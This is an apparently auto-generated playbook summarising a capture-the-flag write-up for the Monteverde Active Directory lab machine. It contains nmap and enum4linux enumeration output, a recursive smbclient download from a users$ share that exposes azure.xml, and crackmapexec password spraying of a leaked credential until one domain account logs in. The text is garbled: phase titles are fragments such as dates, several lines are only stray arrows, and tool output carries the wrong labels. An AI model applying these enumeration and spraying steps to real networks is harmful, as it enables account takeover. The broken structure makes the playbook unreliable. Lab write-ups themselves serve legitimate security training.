# Monteverde - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-72524112FB24616B`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Monteverde/monteverde-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Monteverde/monteverde-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Monteverde - Write-up.

## Concept

Public write-up for Monteverde - Write-up.

## Objective

Reproduce the documented solution for Monteverde - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- again on open ports.
- impacket.
- 2020-08-06
- share.

## Tools

nmap, python, strings, file, john, smbclient, crackmapexec, impacket, evil-winrm

## Phases

### analysis: again on open ports.

, → , → → , , → → ,

**Expected:** $ sudo nmap -sSVC -p
53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49673,49674,49675,49703,49775
...
{target_ip} -oA nmap_services
...
[sudo] password for noraj:
Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-25 22:08 CET
Stats: 0:04:26 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 99.34% done; ETC: 22:12 (0:00:01 remaining)
Nmap scan report for {target_ip}
Host is up (0.031s latency).
...
PORT
STATE SERVICE
VERSION
53/tcp
open domain?
| fingerprint-strings:
|
DNSVersionBindReqTCP:
|
version
|_
bind
88/tcp
open kerberos-sec Microsoft Windows Kerberos (server time: 2020-03-25 20:20:31Z)
135/tcp
open msrpc
Microsoft Windows RPC
139/tcp
open netbios-ssn
Microsoft Windows netbios-ssn
389/tcp
open ldap
Microsoft Windows Active Directory LDAP (Domain:
MEGABANK.LOCAL0., Site: Default-First-Site-Name)
...
445/tcp
open microsoft-ds?
464/tcp
open kpasswd5?
593/tcp
open ncacn_http
Microsoft Windows RPC over HTTP 1.0
636/tcp
open tcpwrapped
3268/tcp open ldap
Microsoft Windows Active Directory LDAP (Domain:
MEGABANK.LOCAL0., Site: Default-First-Site-Name)
...
3269/tcp open tcpwrapped
5985/tcp open http
Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)

### analysis: impacket.

→ , → ,

```python
============================================
|
Nbtstat Information for {target_ip}
|
============================================
Looking up status of {target_ip}
No reply from {target_ip}
```

**Expected:** $ cme smb {target_ip}
SMB
{target_ip}
445
MONTEVERDE
[*] Windows 10.0 Build 17763 x64
(name:MONTEVERDE) (domain:MEGABANK) (signing:True) (SMBv1:False)
...
$ enum4linux -a {target_ip}
Starting enum4linux v0.8.9 ( http://labs.portcullis.co.uk/application/enum4linux/ ) on Wed Mar
25 22:30:29 2020
...
==========================
|
Target Information
|
==========================
Target ........... {target_ip}
RID Range ........ 500-550,1000-1050
Username ......... ''
Password ......... ''
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none
...
====================================================
|
Enumerating Workgroup/Domain on {target_ip}
|
====================================================
[E] Can't find workgroup/domain
...
=====================================
|
Session Check on {target_ip}
|

### analysis: 2020-08-06

→ , → , → , → , → , , → , → , →

**Expected:** =====================================
[+] Server {target_ip} allows sessions using username '', password ''
[+] Got domain/workgroup name:
...
===========================================
|
Getting domain SID for {target_ip}
|
===========================================
Unable to initialize messaging context
Domain Name: MEGABANK
Domain Sid: S-1-5-21-391775091-850290835-3566037492
[+] Host is part of a domain (not a workgroup)
...
======================================
|
OS information on {target_ip}
|
======================================
[+] Got OS info for {target_ip} from smbclient:
[+] Got OS info for {target_ip} from srvinfo:
Unable to initialize messaging context
Could not initialise srvsvc. Error was NT_STATUS_ACCESS_DENIED
...
=============================
|
Users on {target_ip}
|
=============================
index: 0xfb6 RID: 0x450 acb: 0x00000210 Account: AAD_987d7f2f57d2
Name: AAD_987d7f2f57d2
Desc: Service account for the Synchronization Service with installation identifier
...
05c97990-7587-4a3d-b312-309adfc172d9 running on computer MONTEVERDE.
...
index: 0xfd0 RID: 0xa35 acb: 0x00000210 Account: dgalanos
Name: Dimitris Galanos Desc:
(null)
...
index: 0xedb RID

### analysis: share.

→ ,

**Expected:** $ smbclient '\\{target_ip}\users$' -U 'SABatchJobs'
Unable to initialize messaging context
Enter WORKGROUP\SABatchJobs's password:
Try "help" to get a list of possible commands.
smb: \> recuse on
recuse: command not found
smb: \> recurse on
smb: \> prompt off
smb: \> mget *
getting file \mhope\azure.xml of size 1212 as azure.xml (4,8 KiloBytes/sec) (average 4,8
KiloBytes/sec)

### analysis: It seems a password is leaked, let’s try credential stuffing: maybe we can re-use one of the accounts.

→ , → ,

**Expected:** $ cme smb {target_ip} -u ../users.txt -p '4n0therD4y@n0th3r$'
SMB
{target_ip}
445
MONTEVERDE
[*] Windows 10.0 Build 17763 x64
(name:MONTEVERDE) (domain:MEGABANK) (signing:True) (SMBv1:False)
...
SMB
{target_ip}
445
MONTEVERDE
[-]
MEGABANK\AAD_987d7f2f57d2:4n0therD4y@n0th3r$ STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
MONTEVERDE
[+] MEGABANK\mhope:4n0therD4y@n0th3r$

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Monteverde/monteverde-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Monteverde/monteverde-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
